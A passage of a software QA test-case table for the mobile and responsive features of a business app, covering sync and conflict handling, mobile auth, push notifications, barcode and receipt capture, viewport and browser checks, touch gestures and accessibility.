| TC-MOB-008 | Mobile & Responsive | Mobile sync push â€” deletes record | Existing product synced | 1. POST /api/mobile/sync/push `{"changes":[{"collection":"products","operation":"delete","filter":{"_id":"<id>"}}]}` | 200, `applied: 1`, server record deleted |
| TC-MOB-009 | Mobile & Responsive | Mobile sync pull â€” retrieves new records | New records exist on server | 1. POST /api/mobile/sync/pull `{"lastSync":"2026-06-01T00:00:00Z","collections":["products","parties"]}` with JWT | 200, `changes` contains records created after lastSync |
| TC-MOB-010 | Mobile & Responsive | Mobile sync pull â€” returns empty if no changes | No new records since lastSync | 1. POST /api/mobile/sync/pull `{"lastSync":"2099-01-01T00:00:00Z"}` with JWT | 200, `changes: []` |
| TC-MOB-011 | Mobile & Responsive | Mobile offline queue â€” enqueue pending changes | Network unavailable simulation | 1. Disconnect network 2. Make changes on mobile client 3. Check queue | Changes stored in local queue as `pending` operations |
| TC-MOB-012 | Mobile & Responsive | Mobile offline queue â€” flush on reconnection | Pending offline changes | 1. Reconnect network 2. Trigger sync push from queue | Queue flushed, `applied: N`, server reflects changes |
| TC-MOB-013 | Mobile & Responsive | Mobile sync conflict resolution â€” server wins by default | Client and server both modified same record | 1. POST /api/mobile/sync/push with stale `updatedAt` | 200, `conflicts` array with `_id`, `serverVersion` data, `applied: 0` |
| TC-MOB-014 | Mobile & Responsive | Mobile sync conflict â€” force client resolution | Client sends force flag | 1. POST /api/mobile/sync/push `{"changes":[{"collection":"products","operation":"update","filter":{"_id":"<id>"},"data":{"name":"ClientName"},"force":true}]}` | 200, `applied: 1`, client data overwrites server |
| TC-MOB-015 | Mobile & Responsive | Mobile namespace stripping â€” /api/mobile/sales dispatches to sales | pf-mobile-api enabled | 1. GET /api/mobile/sales with JWT | 200, same response as /api/sales (api_entry strips /mobile/ prefix) |
| TC-MOB-016 | Mobile & Responsive | Mobile namespace stripping â€” /api/mobile/parties dispatches to parties | pf-mobile-api enabled | 1. GET /api/mobile/parties with JWT | 200, same response as /api/parties |
| TC-MOB-017 | Mobile & Responsive | Mobile namespace stripping â€” /api/mobile/products dispatches to products | pf-mobile-api enabled | 1. GET /api/mobile/products with JWT | 200, same response as /api/products |
| TC-MOB-018 | Mobile & Responsive | Mobile namespace stripping â€” /api/mobile/customers dispatches to customers | pf-mobile-api enabled | 1. GET /api/mobile/customers with JWT | 200, same response as /api/customers |
| TC-MOB-019 | Mobile & Responsive | Mobile CRUD â€” create product from mobile | pf-mobile-api enabled, valid JWT | 1. POST /api/mobile/products `{"name":"MobProd","sku":"MOB-002","rate":150}` | 200, product created |
| TC-MOB-020 | Mobile & Responsive | Mobile CRUD â€” update party from mobile | pf-mobile-api enabled | 1. PATCH /api/mobile/parties/<id> `{"phone":"+919999999999"}` with JWT | 200, party phone updated |
| TC-MOB-021 | Mobile & Responsive | Mobile CRUD â€” delete product from mobile | pf-mobile-api enabled | 1. DELETE /api/mobile/products/<id> with admin JWT | 200, product deleted |
| TC-MOB-022 | Mobile & Responsive | Mobile CRUD â€” create sale from mobile | Party and product exist | 1. POST /api/mobile/sales `{"party":"<id>","items":[{"product":"<id>","qty":1,"rate":200}]}` with JWT | 200, sale created |
| TC-MOB-023 | Mobile & Responsive | Mobile auth â€” login from mobile endpoint | User exists | 1. POST /api/mobile/auth/login `{"username":"mobileuser","password":"Mob!le123"}` | 200, returns `access_token` and `refresh_token` |
| TC-MOB-024 | Mobile & Responsive | Mobile auth â€” login with invalid credentials returns 401 | User exists | 1. POST /api/mobile/auth/login `{"username":"mobileuser","password":"wrong"}` | 401, `{"error":"Invalid credentials"}` |
| TC-MOB-025 | Mobile & Responsive | Mobile auth â€” token refresh via mobile endpoint | Valid RT | 1. POST /api/mobile/auth/refresh `{"refresh":"<rt>"}` | 200, new tokens issued |
| TC-MOB-026 | Mobile & Responsive | Mobile session handling â€” logout revokes token | Valid session | 1. POST /api/mobile/auth/logout with JWT 2. Reuse same JWT | 200 on logout, 401 on reuse |
| TC-MOB-027 | Mobile & Responsive | Mobile device token registration â€” FCM token | pf-mobile-api enabled | 1. POST /api/mobile/devices `{"device_token":"fcm-abc123","platform":"android","device_name":"Pixel 7"}` with JWT | 200, `{"ok":true,"device_id":"<id>"}` |
| TC-MOB-028 | Mobile & Responsive | Mobile device token registration â€” APNs token | pf-mobile-api enabled | 1. POST /api/mobile/devices `{"device_token":"apns-xyz789","platform":"ios","device_name":"iPhone 15"}` with JWT | 200, device registered |
| TC-MOB-029 | Mobile & Responsive | Mobile device token â€” duplicate token update | Device exists | 1. POST /api/mobile/devices with same FCM token again | 200, existing device updated (no duplicate) |
| TC-MOB-030 | Mobile & Responsive | Mobile push notification delivery â€” sale created | Device registered, valid JWT | 1. POST /api/mobile/sales (triggers push) 2. Check push service | Push notification sent to registered device with sale details |
| TC-MOB-031 | Mobile & Responsive | Mobile push notification â€” payment received | Device registered | 1. POST /api/mobile/payments with valid data | Push sent with payment amount and party name |
| TC-MOB-032 | Mobile & Responsive | Mobile push notification â€” low stock alert | Product stock below threshold | 1. PATCH /api/products/<id> `{"stock":1}` where minimumStock=10 | Push sent: "Low stock: Product XYZ (1 remaining)" |
| TC-MOB-033 | Mobile & Responsive | Mobile push notification â€” sync reminder | No sync in 24h | 1. Simulate 24h without sync | Push sent: "It's been 24 hours since last sync" |
| TC-MOB-034 | Mobile & Responsive | Mobile data pagination on small screen â€” compact mode | pf-mobile-api enabled | 1. GET /api/mobile/products?pageSize=25 with JWT | 200, data array with 25 items, response suitable for mobile viewport |
| TC-MOB-035 | Mobile & Responsive | Mobile form validation errors display | pf-mobile-api enabled | 1. POST /api/mobile/sales with invalid party ID | 400, `{"error":"Party not found"}` â€” clear error message suitable for mobile UI |
| TC-MOB-036 | Mobile & Responsive | Mobile barcode scanning integration | pf-mobile-api enabled | 1. POST /api/mobile/products/scan `{"barcode":"8901234567890"}` with JWT | 200, product matched by barcode, or 404 if not found |
| TC-MOB-037 | Mobile & Responsive | Mobile barcode scanning â€” lookup product by barcode | Product with barcode field exists | 1. POST /api/mobile/products/scan `{"barcode":"8901234567890"}` with JWT | 200, returns matched product details |
| TC-MOB-038 | Mobile & Responsive | Mobile camera for receipt capture | pf-mobile-api enabled | 1. POST /api/mobile/upload/receipt with multipart image and JWT | 200, receipt uploaded, returns URL for receipt |
| TC-MOB-039 | Mobile & Responsive | Mobile camera â€” receipt OCR extraction | Receipt image valid | 1. POST /api/mobile/receipts/ocr with image file and JWT | 200, returns extracted text: items, total, date |
| TC-MOB-040 | Mobile & Responsive | Mobile offline data availability â€” cached bootstrap | Previously bootstrapped | 1. GET /api/mobile/bootstrap 2. Store response locally 3. Go offline 4. Show stored data | Offline mode shows last known bootstrap data |
| TC-MOB-041 | Mobile & Responsive | Mobile data sync on reconnection | Offline changes made | 1. Make offline changes (create product) 2. Reconnect 3. Auto-sync | Product synced to server, confirmation received |
| TC-MOB-042 | Mobile & Responsive | Mobile background sync â€” periodic sync | App in background | 1. Enable background sync 2. App goes to background 3. New server data appears | Background sync pulls new data, updates local cache |
| TC-MOB-043 | Mobile & Responsive | Mobile background sync â€” conflict queue | Offline edits conflict | 1. Edit offline 2. Server edited same 3. Background sync | Conflict recorded, user notified on next app open |
| TC-MOB-044 | Mobile & Responsive | Responsive test â€” 320px width (Mobile S) | Desktop browser | 1. Set viewport to 320px width 2. Load /api/mobile/bootstrap | Layout renders without horizontal scroll, elements stack vertically |
| TC-MOB-045 | Mobile & Responsive | Responsive test â€” navigation at 320px | Desktop browser | 1. Set viewport to 320px 2. Navigate to mobile app | Hamburger menu visible, sidebar hidden by default |
| TC-MOB-046 | Mobile & Responsive | Responsive test â€” 375px (iPhone) | Desktop browser | 1. Set viewport to 375px x 667px 2. Load mobile sales list | Sales list renders with single-column layout, touch-friendly buttons |
| TC-MOB-047 | Mobile & Responsive | Responsive test â€” 414px (iPhone Plus) | Desktop browser | 1. Set viewport to 414px x 896px 2. Load product creation form | Form fields full width, submit button accessible without scrolling |
| TC-MOB-048 | Mobile & Responsive | Responsive test â€” 768px (iPad portrait) | Desktop browser | 1. Set viewport to 768px x 1024px 2. Load dashboard | Two-column layout, sidebar can be shown, content properly spaced |
| TC-MOB-049 | Mobile & Responsive | Responsive test â€” 1024px (iPad landscape) | Desktop browser | 1. Set viewport to 1024px x 768px 2. Load sales report | Multi-column table visible, filters in sidebar, chart renders properly |
| TC-MOB-050 | Mobile & Responsive | Responsive test â€” 1440px (Desktop) | Desktop browser | 1. Set viewport to 1440px x 900px 2. Load full dashboard | Full layout with fixed sidebar, top navbar, main content area, widgets grid |
| TC-MOB-051 | Mobile & Responsive | Responsive test â€” 1920px (Wide screen) | Desktop browser | 1. Set viewport to 1920px x 1080px 2. Load trial balance | Full-width tables, no whitespace issues, data density appropriate |
| TC-MOB-052 | Mobile & Responsive | Browser: Chrome latest â€” CRUD operations | Chrome browser | 1. Perform login, create sale, view report in Chrome | All operations work, console has 0 errors |
| TC-MOB-053 | Mobile & Responsive | Browser: Chrome latest â€” file upload | Chrome browser | 1. POST /api/upload/document via Chrome | File upload works, MIME types correct |
| TC-MOB-054 | Mobile & Responsive | Browser: Chrome latest â€” local storage for offline | Chrome browser | 1. PWA caches bootstrap data in Chrome | Cache API stores data, offline mode functional |
| TC-MOB-055 | Mobile & Responsive | Browser: Firefox latest â€” CRUD operations | Firefox browser | 1. Perform login, create product, view parties in Firefox | All operations work, no CORS issues |
| TC-MOB-056 | Mobile & Responsive | Browser: Firefox latest â€” download reports | Firefox browser | 1. Generate report, download as PDF/CSV in Firefox | File downloads correctly, filename preserved |
| TC-MOB-057 | Mobile & Responsive | Browser: Firefox latest â€” WebSocket for live updates | Firefox browser | 1. Real-time data updates (e.g., new sale notification) in Firefox | WebSocket connects, server-sent events rendered |
| TC-MOB-058 | Mobile & Responsive | Browser: Safari latest â€” CRUD operations | Safari browser | 1. Login, navigate, create sale in Safari | All operations work, no cookie/session issues |
| TC-MOB-059 | Mobile & Responsive | Browser: Safari latest â€” date picker format | Safari browser | 1. Open date filter in Safari | Date picker uses local format, values submitted correctly |
| TC-MOB-060 | Mobile & Responsive | Browser: Safari latest â€” IndexedDB for offline | Safari browser | 1. PWA offline data stored in Safari | IndexedDB stores sync data, retrievable offline |
| TC-MOB-061 | Mobile & Responsive | Browser: Edge latest â€” CRUD operations | Edge browser | 1. Login, create party, view reports in Edge | All operations work, no rendering issues |
| TC-MOB-062 | Mobile & Responsive | Browser: Edge latest â€” PDF invoice rendering | Edge browser | 1. Generate invoice, view in browser | PDF renders inline, formatting correct |
| TC-MOB-063 | Mobile & Responsive | Browser: Edge latest â€” PWA installation prompt | Edge browser | 1. Visit app URL in Edge | Install prompt appears (if PWA criteria met) |
| TC-MOB-064 | Mobile & Responsive | Mobile: Android Chrome â€” touch interactions | Android Chrome | 1. Swipe to navigate between screens | Swipe gestures trigger navigation, no accidental clicks |
| TC-MOB-065 | Mobile & Responsive | Mobile: Android Chrome â€” form input | Android Chrome | 1. Tap input fields in sale creation form | Keyboard appears, numeric keyboard for rate/quantity fields |
| TC-MOB-066 | Mobile & Responsive | Mobile: Android Chrome â€” dropdown selection | Android Chrome | 1. Tap party dropdown selector | Native picker appears, selection populates field |
| TC-MOB-067 | Mobile & Responsive | Mobile: Android Chrome â€” camera access | Android Chrome | 1. Tap capture receipt button | Camera permission requested, photo captured, uploaded |
| TC-MOB-068 | Mobile & Responsive | Mobile: Android Chrome â€” barcode scanner | Android Chrome | 1. Tap scan barcode button | Camera opens with barcode overlay, scans code, searches product |
| TC-MOB-069 | Mobile & Responsive | Mobile: Android Chrome â€” push notification permission | Android Chrome | 1. App requests notification permission | Permission dialog shown, FCM token registered on accept |
| TC-MOB-070 | Mobile & Responsive | Mobile: iOS Safari â€” touch interactions | iOS Safari | 1. Swipe gesture on sales list | Gesture works, no 300ms tap delay |
| TC-MOB-071 | Mobile & Responsive | Mobile: iOS Safari â€” form validation | iOS Safari | 1. Submit empty required fields | HTML5 validation shows native tooltip, form not submitted |
| TC-MOB-072 | Mobile & Responsive | Mobile: iOS Safari â€” date input | iOS Safari | 1. Tap date field in filter | Native iOS date picker appears, date selected and formatted |
| TC-MOB-073 | Mobile & Responsive | Mobile: iOS Safari â€” file upload from camera roll | iOS Safari | 1. Tap upload receipt, select from photo library | Photo picker opens, image selected, uploaded |
| TC-MOB-074 | Mobile & Responsive | Mobile: iOS Safari â€” offline mode (no service worker) | iOS Safari | 1. Load app online 2. Toggle airplane mode 3. Navigate | Cached pages load, dynamic data shows offline indicator |
| TC-MOB-075 | Mobile & Responsive | Touch interactions â€” tap target size >= 44px | Any mobile browser | 1. Measure all interactive elements (buttons, links, inputs) | All touch targets >= 44x44px (WCAG 2.5.5) |
| TC-MOB-076 | Mobile & Responsive | Touch interactions â€” swipe to refresh | Mobile browser | 1. Pull down on sales list screen | List refreshes, loading indicator shown, new data fetched |
| TC-MOB-077 | Mobile & Responsive | Touch interactions â€” long press context menu | Mobile browser | 1. Long press on a sale item | Context menu appears with options: View, Edit, Delete, Share |
| TC-MOB-078 | Mobile & Responsive | Gesture support â€” pinch to zoom on charts | Mobile browser | 1. Pinch gesture on report chart | Chart zooms in/out, re-renders at new scale |
| TC-MOB-079 | Mobile & Responsive | Gesture support â€” double tap to like/favorite | Mobile browser | 1. Double tap a product in list | Product marked as favorite, star icon toggled |
| TC-MOB-080 | Mobile & Responsive | Gesture support â€” horizontal swipe on table | Mobile browser | 1. Swipe left on a table row | Reveals action buttons (Edit, Delete) behind the row |
| TC-MOB-081 | Mobile & Responsive | Keyboard navigation â€” Tab through form fields | Desktop browser | 1. Press Tab repeatedly on create party form | Focus moves through fields in logical order: name â†’ type â†’ phone â†’ email â†’ address â†’ submit |
| TC-MOB-082 | Mobile & Responsive | Keyboard navigation â€” Enter submits form | Desktop browser | 1. Focus on submit button, press Enter | Form submitted, data saved |
| TC-MOB-083 | Mobile & Responsive | Keyboard navigation â€” Escape closes modal | Desktop browser | 1. Open delete confirmation modal 2. Press Escape | Modal closes, no action taken |
| TC-MOB-084 | Mobile & Responsive | Keyboard navigation â€” Arrow keys for dropdown | Desktop browser | 1. Focus on autocomplete party selector 2. Type and press Arrow Down | Dropdown opens, arrow keys navigate options |
| TC-MOB-085 | Mobile & Responsive | Keyboard navigation â€” Skip to main content link | Desktop browser | 1. Press Tab on page load | First focusable element is "Skip to main content" link |
| TC-MOB-086 | Mobile & Responsive | Screen reader accessibility â€” form labels | Screen reader (NVDA/VoiceOver) | 1. Navigate to create sale form | All inputs have associated `<label>` elements, announced properly |
| TC-MOB-087 | Mobile & Responsive | Screen reader accessibility â€” error announcements | Screen reader active | 1. Submit form with validation error | Error messages read by screen reader via `aria-live` region |
| TC-MOB-088 | Mobile & Responsive | Screen reader accessibility â€” table navigation | Screen reader active | 1. Navigate to sales list table | Table headers announced, row/column navigation works with screen reader commands |
| TC-MOB-089 | Mobile & Responsive | Screen reader accessibility â€” modal focus trap | Screen reader active | 1. Open confirmation modal | Focus trapped in modal, screen reader announces modal title, close button accessible |
| TC-MOB-090 | Mobile & Responsive | Screen reader accessibility â€” status updates | Screen reader active | 1. Create sale, wait for success notification | Success toast announced via `aria-live="polite"` |
| TC-MOB-091 | Mobile & Responsive | Screen reader accessibility â€” image alt text | Screen reader active | 1. View product with image | Image alt text describes product, read by screen reader |
| TC-MOB-092 | Mobile & Responsive | Mobile â€” offline indicator displayed | Network disconnected | 1. Go offline while app is open | Banner/indicator shows "You are offline. Changes will sync when reconnected." |
| TC-MOB-093 | Mobile & Responsive | Mobile â€” retry sync on reconnection | Offline changes pending | 1. Go offline, make changes 2. Reconnect | Auto-sync triggered, pending changes count reduces to 0 |
| TC-MOB-094 | Mobile & Responsive | Mobile â€” conflict resolution UI | Sync conflict exists | 1. Trigger conflict via sync push | UI shows conflict dialog with "Keep Server" / "Keep Local" options |
| TC-MOB-095 | Mobile & Responsive | Mobile â€” dashboard widgets responsive layout | Mobile browser | 1. View dashboard at 375px | Widgets stack vertically: summary cards on top, charts below, recent activity at bottom |
| TC-MOB-096 | Mobile & Responsive | Mobile â€” bottom navigation bar | Mobile browser | 1. Open mobile app at 375px | Bottom nav bar with 4-5 icons: Home, Sales, Products, Reports, More |
| TC-MOB-097 | Mobile & Responsive | Mobile â€” pull-to-refresh on all list pages | Mobile browser | 1. Pull down on products list | List refreshes, data updated from server |
| TC-MOB-098 | Mobile & Responsive | Mobile â€” infinite scroll pagination | Mobile browser, 100+ records | 1. Scroll to bottom of sales list | Next page auto-loads, appended to list (no manual pagination) |
| TC-MOB-099 | Mobile & Responsive | Mobile â€” search bar with debounce | Mobile browser | 1. Type in search field on parties list | Results filter as user types (300ms debounce), no excessive API calls |
| TC-MOB-100 | Mobile & Responsive | Mobile â€” empty state when no data | Fresh workspace, no records | 1. Navigate to sales screen with no sales | Empty state illustration displayed: "No sales yet. Create your first sale!" with CTA button |
